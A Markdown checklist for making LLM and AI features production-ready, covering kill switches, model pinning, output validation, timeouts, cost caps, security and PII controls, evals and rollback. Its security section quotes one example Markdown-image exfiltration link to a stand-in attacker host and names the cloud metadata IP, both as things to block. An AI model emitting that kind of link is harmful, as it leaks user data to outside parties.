# LLM & AI Feature Production Readiness Checklist (.md)


## Pre-Ship Quick Gate (10-Minute Go/No-Go Review)
- [ ] **Feature flag & kill switch verified:** Runtime toggle disables the LLM feature or reverts to a deterministic non-AI path without a redeploy.
- [ ] **Model ID pinned:** Exact immutable snapshot ID configured (no floating `-latest` aliases) with explicit `temperature`, `top_p`, and `reasoning_effort` (if applicable).
- [ ] **Hard token & timeout caps set:** Every model call specifies `max_tokens`/`max_completion_tokens`, request timeout, and total orchestration deadline.
- [ ] **Schema & fallback safe:** Unparseable, truncated (`finish_reason == "length"`), or refused outputs fail gracefully with zero unhandled exceptions or UI breakage.
- [ ] **Cost blast radius bounded:** Per-user rate limit, loop/step cap, and provider/account spend alert + hard cap active before traffic ramp.
- [ ] **Authz & data boundary confirmed:** Tenant ACLs enforced server-side before retrieval/tool calls; PII redaction and zero-data-retention/no-training contract verified.
- [ ] **Eval baseline passed:** CI/offline eval meets agreed thresholds on golden set, adversarial cases, and latency/cost budgets; regression diff reviewed.
- [ ] **Observability live:** Structured trace logs emit `prompt_version`, `model_id`, token counts, computed cost, `finish_reason`, latency/TTFT, and user feedback correlation ID.
- [ ] **Rollback tested:** Reverting prompt version, model ID, or retriever index executes cleanly in staging in < 2 minutes.
- [ ] **Owner & runbook linked:** On-call team, alert routing, and outage/cost-spike/bad-output runbook linked in the release ticket.

## Prompt Architecture, Versioning & Input Boundaries
- [ ] **Prompts as code:** All system, developer, and few-shot templates live in version control with semantic version tags (`prompt_id@semver`), code review, and immutable deploy artifacts—never unversioned DB edits without audit history.
- [ ] **Pinned generation config:** `model_id`, `temperature`, `top_p`, `frequency_penalty`/`presence_penalty`, `seed` (where supported), stop sequences, and tool-choice rules are versioned *alongside* the prompt template.
- [ ] **Strict role separation:** Privileged instructions stay strictly in `system`/`developer` roles; untrusted user text, RAG chunks, and tool outputs stay in `user`/`tool` roles only.
- [ ] **Delimiter & escaping hygiene:** Untrusted segments wrapped in explicit delimiters (e.g., XML tags or fenced blocks) with delimiter-collision escaping applied before interpolation.
- [ ] **Prompt cache alignment:** Static instructions, tool schemas, and stable few-shot examples placed at the prefix; volatile timestamps, user IDs, and retrieved chunks placed at the suffix to maximize prefix-cache hits.
- [ ] **Input normalization & bounds:** Enforce min/max byte and character caps, strip null bytes/invisible control characters, reject unsupported MIME/binary payloads, and define behavior for empty, whitespace-only, emoji, and non-English inputs.
- [ ] **Tokenizer-aware truncation:** Bound total input + conversation history + retrieved context to `context_window - max_output_tokens - safety_margin` using the provider's tokenizer; prefer middle-out/oldest-turn/low-rank-chunk pruning over naive string slicing.
- [ ] **Template unit tests:** Automated tests render every prompt branch against empty, missing, null, max-length, and special-character variables (`{{`, `}}`, quotes, JSON, XML tags) to catch injection or broken placeholders.
- [ ] **Zero environment leaks:** No API keys, internal hostnames, stack traces, debug flags, or hardcoded prod IDs embedded in prompt strings.
- [ ] **Config-driven model migration:** Prompt formatting logic decouples provider-specific message schemas via a thin adapter so switching models/providers doesn't scatter string hacks across app code.

## Structured Output Validation, Parsing & Schema Safety
- [ ] **Constrained decoding enabled:** Use provider-native structured outputs / strict JSON Schema mode (or strict tool-call schemas) wherever supported rather than "return valid JSON only" prompt instructions.
- [ ] **Flat, minimal schemas:** Keep schemas concise with unambiguous field names, explicit `required` fields, `additionalProperties: false`, tight enums, and minimal nesting to reduce generation failures and schema-token overhead.
- [ ] **Runtime validation mandatory:** Validate every LLM payload against a strict runtime schema (e.g., Zod, Pydantic, JSON Schema validator) even when provider strict mode is enabled.
- [ ] **Check `finish_reason` before parsing:** Explicitly branch on `stop`, `length`, `content_filter`, `tool_calls`, and `refusal`—never pass truncated or refused payloads into downstream parsers or persistence.
- [ ] **Hardened parser fallback (non-strict models):** Strip optional markdown code fences or prose preambles deterministically only when needed; reject ambiguous/multi-object outputs instead of guessing with fragile regexes.
- [ ] **Semantic invariant checks:** Validate business rules beyond types—enums match current catalog, cited IDs/URLs exist in retrieved context, dates are valid/ordered, numeric values are within domain bounds, and totals reconcile.
- [ ] **Bounded self-repair:** Cap parse/validation repair retries at `1–2` attempts with only the concise validation error fed back; fail over to safe fallback if retries exhaust—never loop unboundedly.
- [ ] **No silent coercion:** Log and count schema failures separately from coerced defaults; never fabricate missing critical fields (prices, permissions, medical/legal values) silently.
- [ ] **Output escaping & sink safety:** Treat model output as untrusted before rendering or executing—HTML/Markdown sanitize, parameterize SQL, forbid `eval`/dynamic code execution, and validate tool arguments independently of schema shape.
- [ ] **Schema versioning:** Version output contracts for persisted DB rows, webhooks, caches, and async queues so older/newer deploys remain backwards-compatible during rolling releases.

## Latency, Streaming, Timeouts & Provider Fallback Strategy
- [ ] **Split timeout budgets:** Configure distinct timeouts for TCP/TLS connect, TTFT (time to first token), inter-token stall, per-attempt request, and end-to-end orchestration wall clock.
- [ ] **Propagate cancellation:** Wire client disconnects (`AbortSignal` / Go `context.Context` / task cancel) through to the upstream LLM HTTP stream immediately so abandoned requests stop burning tokens and concurrency slots.
- [ ] **Streaming protocol hardened:** Use SSE or NDJSON with explicit event types (`delta`, `metadata`, `error`, `done`), `X-Accel-Buffering: no` (reverse proxies), periodic keep-alive heartbeats, and documented mid-stream error handling (client renders partial safely or discards cleanly).
- [ ] **UI perceived-latency design:** Stream tokens immediately when UX allows, suppress raw partial JSON from rendering directly, and enforce progressive/optimistic states for slow tool calls or reasoning models.
- [ ] **Selective retry policy:** Retry with exponential backoff + full jitter **only** on transient errors (`429`, `500`, `502`, `503`, `504`, `529`, connect/reset timeouts); fail fast on `400`, `401`, `403`, `404`, `422`, and `content_filter`.
- [ ] **Respect `Retry-After` & retry budget:** Parse provider `Retry-After` headers, cap attempts at `1–2` on synchronous user paths, and enforce a global retry-budget cap (e.g., max 10–20% extra traffic) to prevent retry storms during brownouts.
- [ ] **Circuit breaker & hedged/fallback routing:** Trip circuit breaker on sustained error/latency spikes; route to secondary provider, alternate region, or smaller model with verified prompt/schema parity and distinct failure domain.
- [ ] **Non-AI degraded mode:** Define exact UX when all providers fail—return stale/cached result, deterministic search/rule result, queued async retry job, or explicit retryable error message (never blank screen or hanging spinner).
- [ ] **Async offload for slow tasks:** Move batch jobs, multi-step agents, and calls with p95 > gateway timeout onto durable queues with idempotent workers, backoff, and DLQ handling instead of blocking HTTP worker pools.
- [ ] **Network hygiene:** Enable HTTP keep-alive/connection pooling, co-locate app servers near primary provider regions/private endpoints, and avoid serializing independent sub-calls that can run concurrently (`Promise.all` / fan-out).

## Token Budgets, Rate Limits & Runaway Cost Guardrails
- [ ] **Explicit output cap per call:** Every request sets `max_tokens`/`max_completion_tokens` (and reasoning-token budget where separate) sized to real p99 output length—never rely on model maximum defaults.
- [ ] **Pre-flight token budgeting:** Estimate/count input tokens before calling upstream; reject, summarize, or truncate inputs exceeding the feature's budget before incurring provider charges.
- [ ] **Multi-tier rate limiting:** Enforce RPM, TPM, and concurrent-stream limits per user, per tenant/org, per API key, and globally; apply token-bucket smoothing to prevent sudden queue exhaustion.
- [ ] **Agent & loop circuit breakers:** Bound multi-step workflows with hard `max_steps`, `max_tool_calls`, `max_wall_clock_ms`, `max_cumulative_tokens`, `max_cost_usd`, and duplicate-tool-call loop detection.
- [ ] **Hard spend caps & tier downgrade:** Automate progressive cost controls—alert at 50%/80% budget, shift non-critical traffic to cheaper model tier at 90%, fail closed or queue at 100% daily/monthly cap.
- [ ] **Provider-side isolation & caps:** Separate API keys and billing projects/workspaces per environment (`dev`, `staging`, `prod`) and critical service; configure hard provider dashboard spending limits and low-balance alerts.
- [ ] **Prompt cache & dedupe economics:** Measure cache hit rate on eligible prefixes; apply semantic or exact-match response caching and in-flight request deduplication (singleflight) for repeated/deterministic queries with explicit TTL and invalidation rules.
- [ ] **Cost attribution unit metrics:** Track and alert on `$/request`, `$/active_user`, `$/tenant`, `$/successful_outcome`, input:output token ratio, cache-read %, and reasoning-token share.
- [ ] **Anomaly detection on burn rate:** Fire high-priority alerts on sudden spend spikes (e.g., > 3× trailing baseline over 15 min) or unexpected single-tenant consumption indicating bots, loops, or prompt bloat.
- [ ] **Context growth limits:** Cap conversation history window, retrieved chunk count (`top_k`), and tool-output payload size (truncate oversized API/DB responses returned to the model) to stop quadratic token growth.

## Security, Prompt Injection & Data Privacy (PII) Controls
- [ ] **Zero-trust input assumption:** Treat all user messages, uploaded files, RAG documents, emails, web pages, and MCP/tool responses as untrusted data capable of direct or indirect prompt injection.
- [ ] **Least-privilege tool execution:** Expose only required tools, default to read-only, validate parameters against strict allowlists, and re-check server-side authorization using the authenticated caller session—never trust model-generated `user_id`, `tenant_id`, `role`, or SQL clauses.
- [ ] **Human confirmation for side effects:** Require explicit user confirmation (with exact target/amount preview) before irreversible, financial, destructive, permission-changing, or external-communication actions.
- [ ] **Network & SSRF isolation:** Restrict model-triggered URL fetches, SQL runners, and code sandboxes via egress allowlists, private-IP blocking (`169.254.169.254`, RFC1918), timeouts, read-only DB replicas, and ephemeral containers.
- [ ] **Exfiltration & rendering defenses:** Block untrusted Markdown image/link auto-loads (`![x](https://attacker/leak?d=...)`), sanitize HTML/SVG output, and prohibit echoing system prompts/secrets in responses or error messages.
- [ ] **PII detection & minimization:** Strip, redact, mask, or tokenize PII/PHI/PCI and secrets *before* calling external LLM APIs and before writing prompts/outputs to logs, eval sets, or analytics; send only minimum fields needed for the task.
- [ ] **Provider privacy & compliance verified:** Confirm active Zero Data Retention (ZDR) / no-training opt-out terms, executed DPA/BAA (if applicable), subprocessor list, and data-residency region pinning matching customer commitments.
- [ ] **Tenant-isolated RAG & memory:** Apply authz/tenant/ACL filters **inside** vector/hybrid retrieval queries *before* `top_k` ranking; isolate caches, embeddings, and conversation memory strictly by tenant + permission scope; verify deletion/GDPR right-to-erasure propagates to vector indexes and caches.
- [ ] **Secrets management:** Store provider keys exclusively in a secrets manager/vault with least-privilege IAM, rotation runbook tested, and zero client/browser/mobile bundle exposure.
- [ ] **Abuse & safety guardrails:** Apply bot/captcha protection, auth checks, payload throttling, and input/output content moderation filters proportionate to risk (harmful content, harassment, domain-prohibited advice) with logged block reasons.

## Offline Evals, Regression Baselines & Human Review Workflows
- [ ] **Versioned golden dataset:** Maintain curated, sanitized eval sets in source/artifact control covering core happy paths, boundary/edge cases, multi-turn flows, ambiguous inputs, multilingual samples, expected refusals, and historical prod bugs.
- [ ] **Adversarial & security suite:** Include dedicated prompt-injection, indirect RAG-injection, jailbreak, PII-leak, cross-tenant leakage, and hallucinated-tool-call cases run on every major release.
- [ ] **Deterministic checks first:** Assert schema validity, exact/regex rules, numeric accuracy, citation-ID existence, tool-call selection/arguments, latency, and token cost in code *before* invoking LLM judges.
- [ ] **Calibrated LLM-as-a-judge:** Use versioned rubrics with binary/anchored scales, a pinned judge model (prefer different family from generator to reduce self-bias), randomized A/B order for pairwise evals, and measured agreement (e.g., Cohen's kappa) against human labels.
- [ ] **Decoupled RAG evals:** Track retrieval metrics (`recall@k`, `precision@k`, `MRR`) separately from generation metrics (faithfulness/groundedness, answer relevance, citation accuracy) so index regressions aren't masked by prompt tweaks.
- [ ] **Variance & stochasticity measured:** Run flaky/non-deterministic prompts `N` times per case (`pass@k`, `pass^k`, score distribution) instead of relying on a single green run to catch brittle prompts.
- [ ] **CI/CD regression gates:** Run fast deterministic + smoke evals on every PR; run full suite on prompt, model, schema, retriever, or chunking changes; block merge on statistically meaningful regressions against pinned baseline thresholds.
- [ ] **Contamination & drift hygiene:** Keep a held-out test split strictly excluded from few-shot examples and prompt tuning; periodically add fresh stratified production samples to prevent stale/overfit benchmarks.
- [ ] **Human review workflow:** Define review SLA, clear annotation rubric, blind sampling queue (random prod slice + flagged/low-confidence/downvoted outputs), escalation path, and periodic inter-annotator agreement calibration.
- [ ] **Shadow / canary rollout:** Run new model/prompt versions in shadow mode (or 1% → 10% → 50% → 100% canary/A/B) tracking quality, latency, cost, and business KPIs before full cutover.

## Logging, Tracing, Feedback Loops & Rollback Readiness
- [ ] **End-to-end trace correlation:** Propagate `trace_id`, `span_id`, `request_id`, hashed `user_id`/`tenant_id`, and active `feature_flag` across API gateway, retriever, prompt builder, tool calls, and LLM provider spans.
- [ ] **Complete version tuple logged:** Stamp every inference event with `model_id`, `provider`, `prompt_id@version`, `schema_version`, `retriever_version`, `kb_snapshot_id`, and generation config parameters.
- [ ] **Operational telemetry per span:** Emit TTFT, inter-token latency, total latency, `input_tokens`, `output_tokens`, `cached_tokens`, `reasoning_tokens`, computed `cost_usd`, `finish_reason`, `status_code`, `retry_count`, `fallback_used`, and `cache_hit`.
- [ ] **Privacy-safe payload storage:** Encrypt stored prompt/completion logs, scrub PII/secrets before ingestion, avoid raw user content in stdout/SIEM logs, enforce role-based access, and apply automated retention TTLs + enterprise zero-log opt-out flags.
- [ ] **Immutable tool/action audit log:** Persist tamper-evident audit records for all model-triggered reads/writes/external side effects including caller identity, validated arguments, approval state, and outcome.
- [ ] **Structured feedback capture:** Capture explicit signals (thumbs up/down, reason codes, free-text flag) and implicit signals (user edit distance, copy, regenerate, retry, accept/reject diff, ticket escalation) linked directly to `trace_id` and `prompt_version`.
- [ ] **Closed-loop failure triage:** Maintain a lightweight pipeline (scrubbed/approved) converting production failures, schema errors, and negative feedback directly into new offline eval regression cases.
- [ ] **Dashboards & actionable alerts:** Alert on SLI burn rates—provider/app error rate, schema validation failure rate, `finish_reason == "length"` spike, refusal spike, p95/p99 TTFT & total latency, fallback activation rate, token/cost burn anomaly, and feedback-score drop.
- [ ] **Independent rollback levers:** Verify fast, config-only rollback for (a) prompt version, (b) model/provider route, (c) retrieval index/chunking snapshot, (d) tool access, and (e) full feature kill switch without code revert or DB downtime.
- [ ] **Incident runbook verified:** Document step-by-step mitigations and owner contacts for: upstream provider outage, runaway cost/loop, silent quality regression after model/data change, prompt-injection abuse, and unintended data/PII exposure (including cache/log purge steps).
